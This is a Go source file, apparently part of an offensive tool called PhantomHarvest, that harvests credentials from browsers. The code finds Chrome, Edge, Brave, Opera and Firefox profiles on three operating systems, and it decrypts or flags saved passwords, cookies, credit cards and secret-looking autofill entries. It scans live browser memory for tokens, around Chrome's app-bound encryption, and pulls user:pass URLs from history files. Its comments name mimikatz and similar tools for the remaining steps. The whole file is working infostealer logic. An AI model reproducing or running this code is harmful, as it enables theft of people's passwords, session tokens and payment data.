package harvest

import (
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"

	"github.com/phantom-offensive/PhantomHarvest/internal/decrypt"
)

// Browser profile paths by OS
type browserProfile struct {
	name     string
	paths    []string // relative to user home
	loginDB  string   // SQLite file for saved passwords
	histDB   string   // SQLite file for history
	cookieDB string   // SQLite file for cookies
}

func getBrowserProfiles() []browserProfile {
	if runtime.GOOS == "windows" {
		return []browserProfile{
			{
				name: "Chrome",
				paths: []string{
					"AppData/Local/Google/Chrome/User Data/Default",
					"AppData/Local/Google/Chrome/User Data/Profile 1",
					"AppData/Local/Google/Chrome/User Data/Profile 2",
					"AppData/Local/Google/Chrome/User Data/Profile 3",
					"AppData/Local/Google/Chrome/User Data/Profile 4",
				},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name: "Edge",
				paths: []string{
					"AppData/Local/Microsoft/Edge/User Data/Default",
					"AppData/Local/Microsoft/Edge/User Data/Profile 1",
					"AppData/Local/Microsoft/Edge/User Data/Profile 2",
				},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name: "Brave",
				paths: []string{
					"AppData/Local/BraveSoftware/Brave-Browser/User Data/Default",
				},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name: "Opera",
				paths: []string{
					"AppData/Roaming/Opera Software/Opera Stable/Default",
					"AppData/Roaming/Opera Software/Opera Stable/Profile 1",
				},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name: "Firefox",
				paths: []string{
					"AppData/Roaming/Mozilla/Firefox/Profiles",
				},
				loginDB: "logins.json", histDB: "places.sqlite", cookieDB: "cookies.sqlite",
			},
		}
	}

	if runtime.GOOS == "darwin" {
		return []browserProfile{
			{
				name:    "Chrome",
				paths:   []string{"Library/Application Support/Google/Chrome/Default"},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name:    "Chromium",
				paths:   []string{"Library/Application Support/Chromium/Default"},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name:    "Brave",
				paths:   []string{"Library/Application Support/BraveSoftware/Brave-Browser/Default"},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name:    "Edge",
				paths:   []string{"Library/Application Support/Microsoft Edge/Default"},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name:    "Opera",
				paths:   []string{"Library/Application Support/com.operasoftware.Opera/Default"},
				loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
			},
			{
				name:    "Firefox",
				paths:   []string{"Library/Application Support/Firefox/Profiles"},
				loginDB: "logins.json", histDB: "places.sqlite", cookieDB: "cookies.sqlite",
			},
		}
	}

	// Linux paths
	return []browserProfile{
		{
			name: "Chrome",
			paths: []string{
				".config/google-chrome/Default",
				".config/google-chrome/Profile 1",
			},
			loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
		},
		{
			name:    "Chromium",
			paths:   []string{".config/chromium/Default"},
			loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
		},
		{
			name:    "Firefox",
			paths:   []string{".mozilla/firefox"},
			loginDB: "logins.json", histDB: "places.sqlite", cookieDB: "cookies.sqlite",
		},
		{
			name:    "Brave",
			paths:   []string{".config/BraveSoftware/Brave-Browser/Default"},
			loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
		},
		{
			name:    "Opera",
			paths:   []string{".config/opera/Default"},
			loginDB: "Login Data", histDB: "History", cookieDB: "Cookies",
		},
	}
}

// scanBrowsers checks for browser credential databases and history.
func (s *Scanner) scanBrowsers() {
	homes := findHomeDirs(s.root)
	profiles := getBrowserProfiles()

	// Apply domain filter and logins-only to the decrypt package before scanning.
	if s.DomainFilter != "" {
		decrypt.SetDomainFilter(s.DomainFilter)
	}
	if s.LoginsOnly {
		decrypt.SetLoginsOnly(true)
	}

	for _, home := range homes {
		for _, browser := range profiles {
			// Browser filter: skip browsers not in the allow-list.
			if len(s.BrowserFilter) > 0 && !browserAllowed(browser.name, s.BrowserFilter) {
				continue
			}

			for _, relPath := range browser.paths {
				profileDir := filepath.Join(home, relPath)
				if shouldSkipPath(profileDir) {
					continue
				}

				// For Firefox, enumerate profile subdirectories
				if browser.name == "Firefox" && (strings.Contains(relPath, "Profiles") || strings.Contains(relPath, "firefox")) {
					s.scanFirefoxProfiles(profileDir, browser)
					continue
				}

				// Check for Login Data (saved passwords)
				loginPath := filepath.Join(profileDir, browser.loginDB)
				if _, err := os.Stat(loginPath); err == nil {
					decrypted := false
					if s.DecryptBrowsers {
						decrypted = s.decryptChromiumProfile(profileDir, browser.name)
					}
					if !decrypted {
						s.extractChromiumLogins(loginPath, browser.name)
					}
				}

				if s.LoginsOnly {
					continue
				}

				// Check for History (URLs with auth)
				histPath := filepath.Join(profileDir, browser.histDB)
				if _, err := os.Stat(histPath); err == nil {
					s.extractBrowserHistory(histPath, browser.name)
				}

				// Check for Cookies
				cookiePath := filepath.Join(profileDir, browser.cookieDB)
				if _, err := os.Stat(cookiePath); err == nil {
					s.addFinding(Finding{
						Category:   "Browser",
						Type:       "cookie_db",
						File:       cookiePath,
						Key:        browser.name + " Cookies",
						Value:      "(session cookies database — extract with tools)",
						Confidence: ConfMedium,
					})
				}
			}
		}
	}
}

// scanBrowserTokens scans live browser process memory for plaintext auth
// tokens (JWTs, Authorization: Bearer, service API keys). Unlike the disk
// database scan, this works even when Chrome v20 app-bound encryption
// blocks offline cookie decryption — the tokens are already in memory.
func (s *Scanner) scanBrowserTokens() {
	if !decrypt.Enabled() {
		fmt.Fprintln(os.Stderr, "[!] Token extraction requires a binary built with: make build-full")
		return
	}
	findings, err := decrypt.ExtractBrowserTokens()
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] token scan: %v\n", err)
		return
	}
	for _, d := range findings {
		s.addFinding(Finding{
			Category: d.Category, Type: d.Type, File: d.File,
			Key: d.Key, Value: d.Value, Confidence: d.Confidence,
		})
	}
}

// isInterestingAutofill returns true for autofill entries that look like
// secrets rather than PII. Keeps: CTF flags, password/secret/token/cred/
// api_key fields, and high-entropy long values. Drops: names, emails,
// phones, addresses, dropdown placeholders like "Decimal Odds".
func isInterestingAutofill(key, value string) bool {
	kl := strings.ToLower(key)
	vl := strings.ToLower(value)

	// CTF flag formats.
	for _, flag := range []string{"htb{", "puppet{", "flag{", "ctf{", "thm{", "picoctf{"} {
		if strings.Contains(vl, flag) {
			return true
		}
	}

	// Field-name hints that scream "secret".
	for _, hint := range []string{
		"password", "passwd", "pwd",
		"secret", "apikey", "api_key", "api-key",
		"token", "access_token", "auth_token", "bearer",
		"cred", "credential",
		"client_secret", "clientsecret",
		"pin", "cvv", "cvc", "otp", "2fa", "mfa", "totp",
		"ssn", "routing", "account_number",
		"private_key", "ssh_key",
	} {
		if strings.Contains(kl, hint) {
			return true
		}
	}

	// Value-shape heuristic: long high-entropy strings that look like
	// API keys, hashes, or random tokens. Drops short names, phone
	// numbers, addresses, and "Decimal Odds"-style dropdown text.
	if len(value) >= 20 && looksLikeSecret(value) {
		return true
	}
	return false
}

// looksLikeSecret returns true if the string has the mixed-case + digit +
// optional-symbol shape of a credential/token, and is not just a URL or
// sentence.
func looksLikeSecret(s string) bool {
	if strings.Contains(s, " ") || strings.Contains(s, "\t") {
		return false
	}
	if strings.HasPrefix(strings.ToLower(s), "http://") || strings.HasPrefix(strings.ToLower(s), "https://") {
		return false
	}
	var hasUpper, hasLower, hasDigit bool
	for _, r := range s {
		switch {
		case r >= 'A' && r <= 'Z':
			hasUpper = true
		case r >= 'a' && r <= 'z':
			hasLower = true
		case r >= '0' && r <= '9':
			hasDigit = true
		}
	}
	return hasUpper && hasLower && hasDigit
}

// browserAllowed returns true if name (case-insensitive) is in the filter list.
func browserAllowed(name string, filter []string) bool {
	nameLower := strings.ToLower(name)
	for _, f := range filter {
		if strings.ToLower(f) == nameLower {
			return true
		}
	}
	return false
}

// decryptChromiumProfile invokes the decrypt package and converts results
// into harvest.Findings. Returns true if the key was at least retrieved
// (suppressing the discovery-only fallback — we show our own status instead).
func (s *Scanner) decryptChromiumProfile(profileDir, browserName string) bool {
	if !decrypt.Enabled() {
		fmt.Fprintln(os.Stderr, "[!] Decryption support not compiled in. Rebuild with: make build-full")
		return false
	}
	results, err := decrypt.DecryptChromiumProfile(profileDir, browserName)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] decrypt %s: %v\n", browserName, err)
		return false
	}
	// If the decrypt package returned anything at all — even decrypt_failed —
	// we suppress the discovery-only fallback. It would just add noise on top
	// of the more specific status findings we already emitted.
	if len(results) == 0 {
		return false
	}

	gotKey := false
	any := false
	for _, d := range results {
		if d.Type == "decrypt_keys" {
			gotKey = true
		}
		if d.Type == "saved_password" || d.Type == "cookie" || d.Type == "credit_card" || d.Type == "autofill" {
			any = true
		}
		// Autofill is dominated by PII form fields (names, addresses,
		// phones, emails, dropdown placeholders). Default-filter to only
		// secret-looking entries; -all-autofill disables this filter.
		if d.Type == "autofill" && !s.AllAutofill && !isInterestingAutofill(d.Key, d.Value) {
			continue
		}
		category := d.Category
		if d.Type == "autofill" {
			category = "Browser Autofill"
		}
		s.addFinding(Finding{
			Category: category, Type: d.Type, File: d.File,
			Key: d.Key, Value: d.Value, Confidence: d.Confidence,
		})
	}
	// v10 key obtained but all entries are v20-encrypted → tell operator.
	if gotKey && !any {
		s.addFinding(Finding{
			Category:   "Browser",
			Type:       "v20_locked",
			File:       profileDir,
			Key:        browserName + " passwords",
			Value:      "v20 app-bound encrypted — use -v20-memscan with browser open, run as SYSTEM, or -chrome-key",
			Confidence: ConfMedium,
		})
	}
	return true // always suppress discovery fallback when decrypt was attempted
}

// decryptFirefoxProfile invokes the decrypt package for a Firefox profile.
func (s *Scanner) decryptFirefoxProfile(profileDir, browserName string) bool {
	if !decrypt.Enabled() {
		fmt.Fprintln(os.Stderr, "[!] Decryption support not compiled in. Rebuild with: make build-full")
		return false
	}
	results, err := decrypt.DecryptFirefoxProfile(profileDir, browserName)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[!] decrypt %s: %v\n", browserName, err)
		return false
	}
	any := false
	for _, d := range results {
		if d.Type == "saved_password" {
			any = true
		}
		s.addFinding(Finding{
			Category: d.Category, Type: d.Type, File: d.File,
			Key: d.Key, Value: d.Value, Confidence: d.Confidence,
		})
	}
	return any
}

// scanFirefoxProfiles enumerates Firefox profile directories.
func (s *Scanner) scanFirefoxProfiles(profilesDir string, browser browserProfile) {
	entries, err := os.ReadDir(profilesDir)
	if err != nil {
		return
	}

	for _, entry := range entries {
		if !entry.IsDir() {
			continue
		}
		profDir := filepath.Join(profilesDir, entry.Name())
		if shouldSkipPath(profDir) {
			continue
		}

		// Check for logins.json (Firefox stores creds in JSON, encrypted with NSS)
		loginsPath := filepath.Join(profDir, "logins.json")
		if _, err := os.Stat(loginsPath); err == nil {
			if s.DecryptBrowsers && s.decryptFirefoxProfile(profDir, browser.name) {
				continue
			}
			s.addFinding(Finding{
				Category:   "Browser",
				Type:       "firefox_logins",
				File:       loginsPath,
				Key:        "Firefox Saved Passwords",
				Value:      "(encrypted with NSS — decrypt with firefox_decrypt.py)",
				Confidence: ConfHigh,
			})
		}

		// Check for key4.db (Firefox master key database)
		keyPath := filepath.Join(profDir, "key4.db")
		if _, err := os.Stat(keyPath); err == nil {
			s.addFinding(Finding{
				Category:   "Browser",
				Type:       "firefox_key_db",
				File:       keyPath,
				Key:        "Firefox Master Key DB",
				Value:      "(key4.db — needed to decrypt logins.json)",
				Confidence: ConfHigh,
			})
		}

		if s.LoginsOnly {
			continue
		}

		// History
		histPath := filepath.Join(profDir, "places.sqlite")
		if _, err := os.Stat(histPath); err == nil {
			s.extractBrowserHistory(histPath, "Firefox")
		}

		// Bookmarks (title + URL from places.sqlite)
		if s.DecryptBrowsers && decrypt.Enabled() {
			if bms, err := decrypt.DumpFirefoxBookmarks(profDir); err == nil {
				for _, b := range bms {
					s.addFinding(Finding{Category: b.Category, Type: b.Type, File: b.File, Key: b.Key, Value: b.Value, Confidence: b.Confidence})
				}
			}
		}

		// Cookies (session database)
		cookiePath := filepath.Join(profDir, "cookies.sqlite")
		if _, err := os.Stat(cookiePath); err == nil {
			if s.DecryptBrowsers && decrypt.Enabled() {
				if cookies, err := decrypt.DumpFirefoxCookies(profDir); err == nil && len(cookies) > 0 {
					for _, c := range cookies {
						s.addFinding(Finding{Category: c.Category, Type: c.Type, File: c.File, Key: c.Key, Value: c.Value, Confidence: c.Confidence})
					}
				} else {
					s.addFinding(Finding{Category: "Browser", Type: "firefox_cookie_db", File: cookiePath, Key: "Firefox Cookies", Value: "(no cookies or query failed)", Confidence: ConfMedium})
				}
			} else {
				s.addFinding(Finding{Category: "Browser", Type: "firefox_cookie_db", File: cookiePath, Key: "Firefox Cookies", Value: "(session cookies database — extract with tools)", Confidence: ConfMedium})
			}
		}
	}
}

// extractChromiumLogins detects and reports Chromium Login Data databases.
// Passwords are encrypted with DPAPI (Windows) or system keyring (Linux).
// Use tools like: SharpChromium, HackBrowserData, or mimikatz to decrypt.
func (s *Scanner) extractChromiumLogins(dbPath, browserName string) {
	info, err := os.Stat(dbPath)
	if err != nil {
		return
	}

	tool := "HackBrowserData or SharpChromium"
	if runtime.GOOS == "windows" {
		tool = "mimikatz dpapi::chrome or SharpChromium"
	}

	s.addFinding(Finding{
		Category:   "Browser",
		Type:       "login_db",
		File:       dbPath,
		Key:        browserName + " Saved Passwords",
		Value:      fmt.Sprintf("(%d KB — decrypt with %s)", info.Size()/1024, tool),
		Confidence: ConfHigh,
	})

	// Also check for Local State (contains the encryption key)
	localStatePath := filepath.Join(filepath.Dir(filepath.Dir(dbPath)), "Local State")
	if _, err := os.Stat(localStatePath); err == nil {
		s.addFinding(Finding{
			Category:   "Browser",
			Type:       "encryption_key",
			File:       localStatePath,
			Key:        browserName + " Encryption Key",
			Value:      "(Local State — contains encrypted_key for password decryption)",
			Confidence: ConfHigh,
		})
	}
}

// extractBrowserHistory detects browser history databases and scans raw bytes
// for URLs with embedded credentials (no SQLite driver needed).
func (s *Scanner) extractBrowserHistory(dbPath, browserName string) {
	info, err := os.Stat(dbPath)
	if err != nil {
		return
	}

	s.addFinding(Finding{
		Category:   "Browser",
		Type:       "history_db",
		File:       dbPath,
		Key:        browserName + " History",
		Value:      fmt.Sprintf("(%d KB — extract with sqlite3 or BrowserHistoryView)", info.Size()/1024),
		Confidence: ConfMedium,
	})

	// Quick scan of raw bytes for credential URLs (user:pass@host). The
	// browser's History SQLite is stored uncompressed so URL strings
	// appear as plaintext — no sqlite driver needed.
	data, err := os.ReadFile(dbPath)
	if err != nil || len(data) > 50*1024*1024 { // Skip > 50MB
		return
	}

	// Strict regex: scheme://user:pass@host.tld where each piece only
	// contains URL-safe printable ASCII of sensible length, and the host
	// ends in a real-looking TLD (2-24 alpha chars). The old loose
	// pattern was greedy-matching arbitrary binary blobs in SQLite pages
	// and flagging every browsing-history URL as a HIGH credential.
	authURLRe := regexp.MustCompile(`https?://([a-zA-Z0-9._~+-]{2,32}):([a-zA-Z0-9._~!$&*+=%-]{4,64})@([a-zA-Z0-9][a-zA-Z0-9.-]{1,63}\.[a-zA-Z]{2,24})`)
	matches := authURLRe.FindAllStringSubmatch(string(data), 50)
	seen := map[string]bool{}
	for _, match := range matches {
		if len(match) < 4 {
			continue
		}
		user, pass, host := match[1], match[2], match[3]
		// Reject generics / placeholders.
		if isNoisy(pass) || isNoisy(user) {
			continue
		}
		// A "password" containing a slash, space, or quote is almost
		// certainly a path segment matched accidentally.
		if strings.ContainsAny(pass, "/\\ '\"<>`") {
			continue
		}
		// Reject cases where user == pass (e.g. noise like "abc:abc").
		if user == pass {
			continue
		}
		// Deduplicate within this file.
		key := user + "|" + host
		if seen[key] {
			continue
		}
		seen[key] = true
		s.addFinding(Finding{
			Category:   "Browser",
			Type:       "auth_url",
			File:       dbPath,
			Key:        user + "@" + host,
			Value:      fmt.Sprintf("%s:%s", user, pass),
			Confidence: ConfHigh,
		})
	}
}
